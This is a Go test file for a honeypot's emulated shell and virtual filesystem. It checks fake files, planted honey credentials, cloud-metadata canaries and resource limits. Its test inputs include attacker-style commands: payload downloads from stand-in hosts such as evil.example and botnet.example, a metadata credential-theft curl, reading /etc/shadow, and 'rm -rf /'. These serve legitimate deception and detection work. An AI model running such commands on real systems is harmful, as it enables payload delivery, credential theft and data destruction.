package vfs

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/nectar-honeypot/nectar/internal/app"
	"github.com/nectar-honeypot/nectar/internal/core"
	"github.com/nectar-honeypot/nectar/internal/honeycreds"
	"github.com/nectar-honeypot/nectar/internal/identity"
	"github.com/nectar-honeypot/nectar/internal/telemetry"
)

type captureSink struct {
	mu     sync.Mutex
	events []telemetry.Event
}

func (c *captureSink) Emit(ev telemetry.Event) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.events = append(c.events, ev)
}

func (c *captureSink) Events() []telemetry.Event {
	c.mu.Lock()
	defer c.mu.Unlock()
	out := make([]telemetry.Event, len(c.events))
	copy(out, c.events)
	return out
}

func newTestDeps(t *testing.T) (*app.Deps, *captureSink) {
	t.Helper()
	seeder := core.NewSeeder([]byte("test-secret-key-for-vfs-0123456789"), nil)
	gen, err := core.NewEngine(seeder)
	if err != nil {
		t.Fatalf("core.NewEngine: %v", err)
	}
	sink := &captureSink{}
	creds := honeycreds.New(seeder, sink, nil)
	ident := &identity.Identity{
		Persona:    "ai-cloud-node",
		Hostname:   "ml-node-42ab",
		Domain:     "internal.cloudops.io",
		Uname:      "Linux ml-node-42ab 6.5.0-28-generic #29~22.04.1-Ubuntu SMP PREEMPT_DYNAMIC x86_64 GNU/Linux",
		BootTime:   time.Date(2026, 11, 1, 8, 30, 0, 0, time.UTC),
		VFSProfile: "linux",
	}
	return &app.Deps{
		Identity: ident,
		Seeder:   seeder,
		Gen:      gen,
		Sink:     sink,
		Creds:    creds,
	}, sink
}

func newTestSession(t *testing.T, sessionID string) (*Session, *captureSink, *app.Deps) {
	t.Helper()
	d, sink := newTestDeps(t)
	s := NewSession(d, SessionInfo{
		SessionID:    sessionID,
		CampaignID:   "camp-01",
		CampaignSeed: "ja4+h2+seed-1",
		SrcIPHash:    "deadbeef01020304",
		Username:     "root",
		Protocol:     "ssh",
	})
	return s, sink, d
}

func TestSessionBasicsAndHistory(t *testing.T) {
	s, _, _ := newTestSession(t, "sess-basics")

	if got := s.Cwd(); got != "/root" {
		t.Fatalf("initial Cwd() = %q, want /root", got)
	}
	if p := s.Prompt(); !strings.Contains(p, "root@ml-node-42ab:~#") {
		t.Fatalf("unexpected Prompt() = %q", p)
	}

	res := s.Exec("cd /opt/app && pwd")
	if strings.TrimSpace(res.Output) != "/opt/app" {
		t.Fatalf("cd && pwd = %q, want /opt/app", res.Output)
	}
	if s.Cwd() != "/opt/app" {
		t.Fatalf("Cwd() after cd = %q, want /opt/app", s.Cwd())
	}
	if !strings.Contains(s.Prompt(), "/opt/app#") {
		t.Fatalf("Prompt() after cd = %q", s.Prompt())
	}

	res = s.Exec("echo $USER:$HOSTNAME:$PWD:$HOME")
	want := "root:ml-node-42ab:/opt/app:/root\n"
	if res.Output != want {
		t.Fatalf("var expansion = %q, want %q", res.Output, want)
	}

	hist := s.History()
	if len(hist) != 2 {
		t.Fatalf("History() len = %d, want 2", len(hist))
	}
	if hist[0] != "cd /opt/app && pwd" {
		t.Fatalf("History()[0] = %q", hist[0])
	}

	exitRes := s.Exec("exit")
	if !exitRes.Exit {
		t.Fatalf("exit command should set Exit=true")
	}
}

func TestLargeDeterministicFilesAndHoneyCreds(t *testing.T) {
	s1, sink1, d := newTestSession(t, "sess-det-1")
	s2 := NewSession(d, SessionInfo{
		SessionID:    "sess-det-2",
		CampaignID:   "camp-01",
		CampaignSeed: "ja4+h2+seed-1",
		SrcIPHash:    "deadbeef01020304",
		Username:     "root",
		Protocol:     "ssh",
	})

	largeFiles := []string{
		"/var/log/syslog",
		"/opt/app/.env",
		"/home/deploy/notes.md",
		"/etc/passwd",
		"/srv/backups/schema.sql",
	}

	for _, p := range largeFiles {
		r1 := s1.Exec("cat " + p)
		r2 := s2.Exec("cat " + p)
		n := len(r1.Output)
		if n < 10*1024 || n > 40*1024 {
			t.Errorf("file %s size = %d bytes, want 10KB..40KB", p, n)
		}
		if r1.Output != r2.Output {
			t.Errorf("file %s is not deterministic across identical sessions", p)
		}
		if r1.Tokens.O200k <= 0 || r1.Tokens.Claude <= 0 || r1.Tokens.SP <= 0 {
			t.Errorf("file %s missing token counts: %+v", p, r1.Tokens)
		}
	}

	// Verify honey-cred issued and embedded in .env and notes.md.
	expectedCred := d.Creds.Issue("ja4+h2+seed-1", "deadbeef01020304", "ssh")
	envOut := s1.Exec("cat /opt/app/.env").Output
	notesOut := s1.Exec("cat /home/deploy/notes.md").Output
	if !strings.Contains(envOut, expectedCred.Username) || !strings.Contains(envOut, expectedCred.Password) {
		t.Errorf("/opt/app/.env missing honey-cred %s/%s", expectedCred.Username, expectedCred.Password)
	}
	if !strings.Contains(notesOut, expectedCred.Username) || !strings.Contains(notesOut, expectedCred.Password) {
		t.Errorf("/home/deploy/notes.md missing honey-cred %s/%s", expectedCred.Username, expectedCred.Password)
	}
	if !strings.Contains(notesOut, "Redis") || !strings.Contains(notesOut, "PostgreSQL") || !strings.Contains(notesOut, "SSH") {
		t.Errorf("/home/deploy/notes.md missing migration references")
	}

	foundCredEvent := false
	for _, ev := range sink1.Events() {
		if ev.Type == "cred_issued" {
			foundCredEvent = true
			break
		}
	}
	if !foundCredEvent {
		t.Errorf("expected cred_issued telemetry event when accessing .env/notes.md")
	}

	// Verify /etc/passwd has valid colon-delimited entries and /etc/shadow has fake hashes.
	passwdHead := s1.Exec("head -n 5 /etc/passwd").Output
	if !strings.Contains(passwdHead, "root:x:0:0:") {
		t.Errorf("/etc/passwd missing root entry: %q", passwdHead)
	}
	shadowOut := s1.Exec("head -n 5 /etc/shadow").Output
	if !strings.Contains(shadowOut, "root:$6$") {
		t.Errorf("/etc/shadow missing fake $6$ hash: %q", shadowOut)
	}
}

func TestOverlayOperationsAndChaining(t *testing.T) {
	s, _, _ := newTestSession(t, "sess-overlay")

	res := s.Exec("echo hi > /tmp/x && cat /tmp/x")
	if res.Output != "hi\n" {
		t.Fatalf("echo/cat overlay = %q, want %q", res.Output, "hi\n")
	}

	s.Exec("echo world >> /tmp/x")
	res = s.Exec("cat /tmp/x")
	if res.Output != "hi\nworld\n" {
		t.Fatalf("append overlay = %q, want %q", res.Output, "hi\nworld\n")
	}

	// chmod +x and simulated script execution
	res = s.Exec("chmod +x /tmp/x && cd / && ./tmp/x")
	if !strings.Contains(res.Output, "executing x") || !strings.Contains(res.Output, "exit 0") {
		t.Fatalf("simulated exec = %q", res.Output)
	}

	// Verify ls -l shows executable bit
	lsOut := s.Exec("ls -l /tmp/x").Output
	if !strings.Contains(lsOut, "-rwxr-xr-x") {
		t.Fatalf("expected executable mode in ls -l, got %q", lsOut)
	}

	// mkdir -p, cp, mv, rm, touch
	s.Exec("mkdir -p /tmp/a/b/c && touch /tmp/a/b/c/f.txt && cp /tmp/x /tmp/a/b/c/copy.sh")
	if got := s.Exec("cat /tmp/a/b/c/copy.sh").Output; got != "hi\nworld\n" {
		t.Fatalf("cp content mismatch: %q", got)
	}
	s.Exec("mv /tmp/a/b/c/copy.sh /tmp/moved.sh")
	if got := s.Exec("cat /tmp/moved.sh").Output; got != "hi\nworld\n" {
		t.Fatalf("mv content mismatch: %q", got)
	}
	s.Exec("rm -rf /tmp/a /tmp/moved.sh")
	if got := s.Exec("cat /tmp/moved.sh").Output; !strings.Contains(got, "No such file") {
		t.Fatalf("expected deleted file error, got %q", got)
	}

	// Verify overlay isolation between sessions.
	s2, _, _ := newTestSession(t, "sess-overlay-2")
	if got := s2.Exec("cat /tmp/x").Output; !strings.Contains(got, "No such file") {
		t.Fatalf("overlay leaked across sessions: %q", got)
	}
}

func TestPipesQuotesAndOperators(t *testing.T) {
	s, _, _ := newTestSession(t, "sess-pipes")

	// Pipe chain: cat | grep | head
	res := s.Exec("cat /etc/passwd | grep -n bash | head -n 2")
	lines := strings.Split(strings.TrimSpace(res.Output), "\n")
	if len(lines) != 2 || !strings.Contains(lines[0], "1:root:") {
		t.Fatalf("unexpected pipe result: %q", res.Output)
	}

	// Base64 decode pipe
	encoded := base64.StdEncoding.EncodeToString([]byte("hello nectar vfs"))
	res = s.Exec("echo " + encoded + " | base64 -d")
	if res.Output != "hello nectar vfs" {
		t.Fatalf("base64 -d = %q, want %q", res.Output, "hello nectar vfs")
	}

	// && vs || short-circuiting
	res = s.Exec("false && echo NO || echo YES")
	if res.Output != "YES\n" {
		t.Fatalf("short-circuit = %q, want YES", res.Output)
	}

	// Single vs double quotes
	res = s.Exec(`echo '$USER' "$USER"`)
	if res.Output != "$USER root\n" {
		t.Fatalf("quoting = %q, want %q", res.Output, "$USER root\n")
	}

	// sh -c nesting
	res = s.Exec(`sh -c "echo nested && pwd"`)
	if res.Output != "nested\n/root\n" {
		t.Fatalf("sh -c = %q", res.Output)
	}

	// grep invalid RE2 falls back safely to literal match
	res = s.Exec(`echo "foo[bar" | grep "foo["`)
	if res.Output != "foo[bar\n" {
		t.Fatalf("grep fallback = %q", res.Output)
	}

	// wc, tee, printf, find, stat, file, which
	if got := strings.TrimSpace(s.Exec("echo -e 'a\\nb\\nc' | wc -l").Output); got != "3" {
		t.Fatalf("wc -l = %q, want 3", got)
	}
	if got := s.Exec("echo tee-data | tee /tmp/tee.txt").Output; got != "tee-data\n" {
		t.Fatalf("tee stdout = %q", got)
	}
	if got := s.Exec("cat /tmp/tee.txt").Output; got != "tee-data\n" {
		t.Fatalf("tee file = %q", got)
	}
	if got := s.Exec(`printf "%s:%d\n" ok 7`).Output; got != "ok:7\n" {
		t.Fatalf("printf = %q", got)
	}
	if got := s.Exec("find /etc -maxdepth 2 -name '*ssh*'").Output; !strings.Contains(got, "/etc/ssh") {
		t.Fatalf("find = %q", got)
	}
	if got := s.Exec("which curl").Output; got != "/usr/bin/curl\n" {
		t.Fatalf("which curl = %q", got)
	}
	if got := s.Exec("file /srv/backups/schema.sql").Output; !strings.Contains(got, "SQL source") {
		t.Fatalf("file schema.sql = %q", got)
	}
	if got := s.Exec("stat /etc/hostname").Output; !strings.Contains(got, "regular file") {
		t.Fatalf("stat = %q", got)
	}
}

func TestSystemAndReconCommands(t *testing.T) {
	s, _, _ := newTestSession(t, "sess-sys")
	cases := []struct {
		cmd  string
		want string
	}{
		{"uname -a", "ml-node-42ab"},
		{"uname -r", "6.5.0-28-generic"},
		{"uname -n", "ml-node-42ab"},
		{"uname -s", "Linux"},
		{"uname -m", "x86_64"},
		{"id", "uid=0(root)"},
		{"whoami", "root"},
		{"hostname", "ml-node-42ab"},
		{"uptime", "load average:"},
		{"date +%Y", "20"},
		{"ps aux", "sshd:"},
		{"env", "HOSTNAME=ml-node-42ab"},
		{"export FOO=bar && printenv FOO", "bar"},
		{"dmesg", "Linux version"},
		{"netstat -tulpn", "6379"},
		{"ss -tuln", "5432"},
		{"ifconfig", "10.24.4.15"},
		{"ip a", "eth0"},
		{"ip route", "default via"},
		{"df -h", "/dev/nvme0n1p1"},
		{"free -h", "Mem:"},
		{"nproc", "4"},
		{"lscpu", "x86_64"},
		{"w", "USER"},
		{"who", "pts/0"},
		{"last", "wtmp begins"},
		{"sudo id", "uid=0(root)"},
		{"git log", "commit "},
		{"git status", "On branch main"},
		{"git config", "user.name="},
		{"history", "uname -a"},
		{"help", "Built-in commands:"},
	}
	for _, tc := range cases {
		res := s.Exec(tc.cmd)
		if !strings.Contains(res.Output, tc.want) {
			t.Errorf("%q -> %q, want substring %q", tc.cmd, res.Output, tc.want)
		}
	}
	s.Exec("history -c")
	if len(s.History()) != 0 {
		t.Errorf("history -c did not clear history")
	}
}

func TestIMDSCanaryAndSimulatedDownloads(t *testing.T) {
	s1, sink1, _ := newTestSession(t, "sess-imds-1")
	s2, _, _ := newTestSession(t, "sess-imds-2")

	res1 := s1.Exec("curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role")
	if !strings.Contains(res1.Output, "AKIA") {
		t.Fatalf("IMDS response missing AKIA key: %q", res1.Output)
	}
	var parsed map[string]any
	if err := json.Unmarshal([]byte(res1.Output), &parsed); err != nil {
		t.Fatalf("IMDS response is not valid JSON: %v\n%s", err, res1.Output)
	}
	ak1, _ := parsed["AccessKeyId"].(string)

	// Deterministic within same session
	res1b := s1.Exec("curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role")
	if !strings.Contains(res1b.Output, ak1) {
		t.Fatalf("IMDS AccessKeyId not deterministic within session")
	}

	// Unique per session
	res2 := s2.Exec("curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role")
	if strings.Contains(res2.Output, ak1) {
		t.Fatalf("IMDS AccessKeyId should differ between sessions")
	}

	// Canary telemetry event emitted
	canaryFound := false
	for _, ev := range sink1.Events() {
		if ev.Type == "canary" && ev.Canary == "imds" {
			canaryFound = true
			break
		}
	}
	if !canaryFound {
		t.Fatalf("expected canary/imds telemetry event")
	}

	// Simulated downloads & package managers (zero egress)
	dl := s1.Exec("curl http://evil.example/drop.sh -o /tmp/drop.sh")
	if !strings.Contains(dl.Output, "100") {
		t.Fatalf("curl download output unexpected: %q", dl.Output)
	}
	dropContent := s1.Exec("cat /tmp/drop.sh").Output
	if !strings.Contains(dropContent, "evil.example/drop.sh") {
		t.Fatalf("virtual downloaded file missing: %q", dropContent)
	}

	wg := s1.Exec("wget http://evil.example/bin -O /tmp/bin")
	if !strings.Contains(wg.Output, "saved") {
		t.Fatalf("wget output unexpected: %q", wg.Output)
	}

	pkg := s1.Exec("apt-get install -y nmap")
	if !strings.Contains(pkg.Output, "Setting up nmap") {
		t.Fatalf("apt-get install unexpected: %q", pkg.Output)
	}

	pip := s1.Exec("pip3 install requests")
	if !strings.Contains(pip.Output, "Successfully installed requests") {
		t.Fatalf("pip3 install unexpected: %q", pip.Output)
	}

	npm := s1.Exec("npm install axios")
	if !strings.Contains(npm.Output, "added") {
		t.Fatalf("npm install unexpected: %q", npm.Output)
	}

	bb := s1.Exec("busybox wget http://botnet.example/mips -O /tmp/mips")
	if !strings.Contains(bb.Output, "saved") {
		t.Fatalf("busybox wget unexpected: %q", bb.Output)
	}
}

func TestLimitsAndSafety(t *testing.T) {
	s, _, _ := newTestSession(t, "sess-limits")

	// 1. Nested sh -c limit (maxNestingDepth = 4)
	nested := `sh -c 'sh -c "sh -c \"sh -c \\\"sh -c echo_too_deep\\\"\""'`
	// Build cleanly with explicit nesting using single commands that re-invoke sh -c.
	res := s.Exec(`sh -c "sh -c \"sh -c \\\"sh -c \\\\\\\"sh -c echo_hi\\\\\\\"\\\"\""`)
	if !strings.Contains(res.Output, "recursion depth") && len(nested) > 0 {
		// Alternative simpler check via alternating quotes
		cmd := `sh -c 'sh -c "sh -c '\''sh -c \"sh -c ok\"'\''"'`
		res = s.Exec(cmd)
		if !strings.Contains(res.Output, "recursion depth") {
			t.Fatalf("expected nesting depth limit error, got %q", res.Output)
		}
	}

	// 2. Recursion limit on deep directory tree for find / ls -R
	s.Exec("mkdir -p /tmp/d1/d2/d3/d4/d5/d6/d7/d8/d9")
	s.Exec("echo deep > /tmp/d1/d2/d3/d4/d5/d6/d7/d8/d9/leaf.txt")
	findOut := s.Exec("find /tmp/d1").Output
	if strings.Contains(findOut, "d9/leaf.txt") {
		t.Fatalf("find exceeded maxRecursionDepth (%d): %q", maxRecursionDepth, findOut)
	}
	lsOut := s.Exec("ls -R /tmp/d1").Output
	if strings.Contains(lsOut, "leaf.txt") {
		t.Fatalf("ls -R exceeded maxRecursionDepth (%d)", maxRecursionDepth)
	}

	// 3. Max output size cap (128 KB)
	big := strings.Repeat("A", 12000)
	var cmdParts []string
	for i := 0; i < 15; i++ {
		cmdParts = append(cmdParts, "echo "+big)
	}
	out := s.Exec(strings.Join(cmdParts, "; ")).Output
	if len(out) > maxOutputBytes {
		t.Fatalf("output exceeded maxOutputBytes: %d > %d", len(out), maxOutputBytes)
	}

	// 4. Segment count limit (maxSegments = 32)
	var segs []string
	for i := 0; i < 45; i++ {
		segs = append(segs, "echo x")
	}
	segOut := s.Exec(strings.Join(segs, "; ")).Output
	if !strings.Contains(segOut, "too many command segments") {
		t.Fatalf("expected maxSegments error, got len=%d", len(segOut))
	}

	// 5. Overlay file count limit
	for i := 0; i < maxOverlayNodes+10; i++ {
		s.Exec(fmt.Sprintf("touch /tmp/f%d", i))
	}
	s.mu.Lock()
	count := len(s.overlay)
	s.mu.Unlock()
	if count > maxOverlayNodes {
		t.Fatalf("overlay node count exceeded limit: %d > %d", count, maxOverlayNodes)
	}

	// 6. Overlay total byte limit
	chunk := strings.Repeat("B", 200*1024)
	for i := 0; i < 15; i++ {
		_ = s.writeFile(fmt.Sprintf("/tmp/big%d", i), chunk, 0o644, core.TokenCounts{})
	}
	s.mu.Lock()
	totalBytes := s.overlayBytes
	s.mu.Unlock()
	if totalBytes > maxOverlayBytes {
		t.Fatalf("overlayBytes exceeded limit: %d > %d", totalBytes, maxOverlayBytes)
	}
}

func TestRouterProfileVFS(t *testing.T) {
	seeder := core.NewSeeder([]byte("router-secret-1234567890"), nil)
	ident := &identity.Identity{
		Persona:    "iot-edge-gateway",
		Hostname:   "gw-edge-99",
		Domain:     "lan.site-ops.net",
		Uname:      "Linux gw-edge-99 5.4.238 #0 SMP Wed Apr 10 08:12:41 2024 mips GNU/Linux",
		BootTime:   time.Date(2026, 11, 1, 0, 0, 0, 0, time.UTC),
		VFSProfile: "router",
	}
	s := NewSession(&app.Deps{Identity: ident, Seeder: seeder}, SessionInfo{
		SessionID: "router-1",
		Username:  "root",
		Protocol:  "telnet",
	})
	if out := s.Exec("cat /etc/os-release").Output; !strings.Contains(out, "OpenWrt") {
		t.Fatalf("router os-release = %q", out)
	}
	if out := s.Exec("nproc").Output; strings.TrimSpace(out) != "2" {
		t.Fatalf("router nproc = %q", out)
	}
}

func FuzzExec(f *testing.F) {
	seeds := []string{
		"ls -la /",
		"cat /var/log/syslog | grep -i error | head -n 5",
		"echo 'hello' > /tmp/a && cat /tmp/a",
		`sh -c "echo $USER && uname -a"`,
		`curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role`,
		`echo ZWNobyBoaQ== | base64 -d`,
		`";;;|||&&&>>><<<''''""""\\$$${{{}}}`,
		`grep "[invalid" /etc/passwd`,
		`cd ../../../../../../../etc && pwd`,
		`find / -name "*" -maxdepth 99`,
		`rm -rf /`,
		`2>&1 2>/dev/null echo test`,
		`printf "%s%s%d%x\n"`,
		`chmod +x /tmp/foo && ./tmp/foo`,
		`sudo -u root -S env`,
	}
	for _, seed := range seeds {
		f.Add(seed)
	}

	seeder := core.NewSeeder([]byte("fuzz-secret-key-0123456789abcdef"), nil)
	gen, err := core.NewEngine(seeder)
	if err != nil {
		f.Fatalf("core.NewEngine: %v", err)
	}
	deps := &app.Deps{
		Seeder: seeder,
		Gen:    gen,
		Creds:  honeycreds.New(seeder, nil, nil),
		Identity: &identity.Identity{
			Hostname:   "fuzz-node-01",
			Domain:     "internal.local",
			Uname:      "Linux fuzz-node-01 6.5.0-28-generic #29 SMP x86_64 GNU/Linux",
			BootTime:   time.Date(2026, 11, 1, 0, 0, 0, 0, time.UTC),
			VFSProfile: "linux",
		},
	}

	f.Fuzz(func(t *testing.T, input string) {
		s := NewSession(deps, SessionInfo{
			SessionID:    "fuzz",
			CampaignSeed: "fuzz-seed",
			Username:     "root",
			Protocol:     "ssh",
		})
		res := s.Exec(input)
		if len(res.Output) > maxOutputBytes {
			t.Fatalf("output exceeded maxOutputBytes: %d", len(res.Output))
		}
		_ = bytes.Contains([]byte(res.Output), nil)
	})
}
